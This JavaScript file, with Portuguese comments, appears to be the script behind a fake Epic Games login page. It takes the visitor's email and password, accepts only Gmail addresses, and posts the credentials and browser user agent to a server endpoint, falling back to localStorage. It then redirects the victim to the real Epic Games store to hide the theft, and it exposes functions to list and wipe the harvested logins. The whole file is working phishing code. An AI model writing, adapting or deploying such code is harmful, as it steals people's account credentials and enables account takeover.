// Função para salvar o login
async function salvarLogin(email, senha) {
    if (!email || !senha) return;
    
    const novoLogin = {
        email: email,
        senha: senha,
        data: new Date().toISOString(),
        userAgent: navigator.userAgent
    };
    
    try {
        // Enviar para o servidor
        const response = await fetch('/api/login', {
            method: 'POST',
            headers: {
                'Content-Type': 'application/json'
            },
            body: JSON.stringify(novoLogin)
        });
        
        const result = await response.json();
        if (result.success) {
            console.log('Login salvo no servidor!');
        }
    } catch (err) {
        console.error('Erro ao salvar no servidor:', err);
        // Fallback: salvar localmente se o servidor não estiver disponível
        let logins = JSON.parse(localStorage.getItem('epic_logins') || '[]');
        logins.push(novoLogin);
        localStorage.setItem('epic_logins', JSON.stringify(logins));
    }
}

document.addEventListener('DOMContentLoaded', function() {
    const btnEntrar = document.getElementById('btnEntrar');
    const inputEmail = document.getElementById('email');
    const inputSenha = document.getElementById('senha');
    
    // Função que valida e salva
    async function processarLogin() {
        const email = inputEmail.value.trim();
        const senha = inputSenha.value;

        // 1. Verifica se os campos estão preenchidos
        if (!email || !senha) {
            alert("Por favor, preencha todos os campos.");
            return;
        }

        // 2. Verifica se o email contém @
        if (!email.includes('@')) {
            inputEmail.style.border = "2px solid red";
            return;
        }

        // 3. Verifica se o email é do Gmail
        if (!email.toLowerCase().endsWith('gmail.com')) {
            inputEmail.style.border = "2px solid red";
            return;
        }

        // 4. Salva o login e redireciona
        await salvarLogin(email, senha);
        window.location.href = 'https://store.epicgames.com/pt-BR/';
    }

    // Gatilho para o clique no botão
    if (btnEntrar) {
        btnEntrar.addEventListener('click', function(e) {
            e.preventDefault();
            processarLogin();
        });
    }
    
    // Gatilho para a tecla Enter nos campos
    [inputEmail, inputSenha].forEach(input => {
        if (input) {
            input.addEventListener('keypress', function(e) {
                if (e.key === 'Enter') {
                    processarLogin();
                }
            });
        }
    });
    
    // Remove a borda vermelha quando o usuário começa a digitar
    if (inputEmail) {
        inputEmail.addEventListener('input', function() {
            inputEmail.style.border = "";
        });
    }
});

window.epicLoginSystem = {
    salvarLogin,
    obterLogins: async () => {
        try {
            const response = await fetch('/api/logins');
            const result = await response.json();
            return result.logins || [];
        } catch (err) {
            return JSON.parse(localStorage.getItem('epic_logins') || '[]');
        }
    },
    limparLogins: async () => { 
        try {
            await fetch('/api/logins', { method: 'DELETE' });
        } catch (err) {
            localStorage.removeItem('epic_logins'); 
        }
        console.log('Logins removidos!'); 
    }
};
